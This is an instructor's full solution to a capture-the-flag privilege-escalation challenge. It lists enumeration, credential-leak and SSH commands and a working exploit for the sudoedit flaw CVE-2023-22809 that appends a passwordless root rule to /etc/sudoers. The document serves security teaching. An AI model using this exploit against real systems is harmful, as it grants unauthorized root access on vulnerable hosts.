# Restricted Maintenance — Full Solution

> **CONFIDENTIAL: organizer/instructor only.** Spoils the whole challenge. Execute these commands exclusively in the intentionally vulnerable offline CTF VM.

## Intended attack chain

`player` session → local service enumeration → leaked web backup → SSH as `analyst` → sudoedit policy bypass (CVE-2023-22809) → root-protected flag.

### 1. Enumerate local services

From the `player` session in the imported VM:

```bash
whoami
nmap -sV -p- 127.0.0.1
```

Find a maintenance HTTP site on **8080/tcp** and SSH on **2222/tcp**.

### 2. Investigate the HTTP service

```bash
curl -s http://127.0.0.1:8080/
curl -s http://127.0.0.1:8080/robots.txt
curl -s http://127.0.0.1:8080/backups/maintenance.bak
```

`robots.txt` points toward the backup directory. The backup exposes synthetic credentials:

```ini
[ssh]
username=analyst
password=LabOnly-2026-Maintenance
```

### 3. Obtain an unprivileged shell on the target

```bash
ssh -p 2222 analyst@127.0.0.1
```

Use the password from the backup. Once connected, verify that this is a restricted account:

```bash
whoami
sudo -l
sudo --version | head -1
cat /root/flag.txt
```

Expected findings:

- Login as `analyst` works.
- `cat /root/flag.txt` is denied.
- The installed sudo version is **1.9.12p1**.
- The sudoers policy allows only `sudoedit /etc/maintenance/service.conf` as root, without a password.

### 4. Identify and exploit CVE-2023-22809

The affected `sudoedit` implementation mishandles additional arguments from a user-controlled editor variable. Under this restricted sudoers rule, an attacker can cause an unauthorized file to be processed as an additional edit target.

Within this *isolated training target*, run:

```bash
EDITOR='vi -- /etc/sudoers' sudoedit /etc/maintenance/service.conf
```

The injected `-- /etc/sudoers` causes the vulnerable edit workflow to include the otherwise unauthorized sudoers file.

In the editor, append this test-lab rule to `/etc/sudoers`:

```text
analyst ALL=(root) NOPASSWD: ALL
```

Save with `:wq`. Preserve the existing sudoers syntax. This is a lab-only demonstration of the impact of unauthorized editing of a root-managed policy file.

Verify the resulting escalation:

```bash
sudo -n id
sudo cat /root/flag.txt
```

The `id` command should report `uid=0(root)`. The second command reveals the flag configured for this VM. **Do not assume the temporary development flag is the released flag.**

### 5. Reset the exercise

Exit SSH and reboot the **VirtualBox VM**, not just the target container. The VM's systemd reset service is intended to remove and recreate the Docker target from the unchanged image, restoring the original sudoers configuration.

After reboot, the restricted `analyst` account should again lack root access. Validate this in the final exported OVA.

## Root cause and learning outcome

CVE-2023-22809 affects upstream sudo **1.8.0–1.9.12p1**. Improper handling of editor-command arguments allows extra files to be added to a sudoedit operation, bypassing an otherwise limited file-editing rule. The vulnerability was fixed in sudo **1.9.12p2**. The exploit is only viable with the relevant sudoedit permissions and vulnerable configuration; a version number alone does not guarantee exploitability.

Relevant source: https://www.openwall.com/lists/oss-security/2023/01/19/1

Security lesson: narrowly scoped privileged editing permissions can become a privilege-escalation primitive when argument handling is flawed.

## Difficulty review

The task includes multiple technically connected decisions, but its first three stages are straightforward. Knowledge of the public CVE greatly reduces the difficulty. Rate it **Hard provisionally**; validate with a student who does not know the attack path, tracking actual completion time, hints used and unintended shortcuts.

## Known unintended shortcut

Because the appliance is locally distributed, participants with complete control of the OVA can inspect its disk or Docker image to locate the flag without performing the exploit. An instructor-hosted isolated instance would provide stronger enforcement of the intended solve path. This limitation should be disclosed rather than treated as solved.
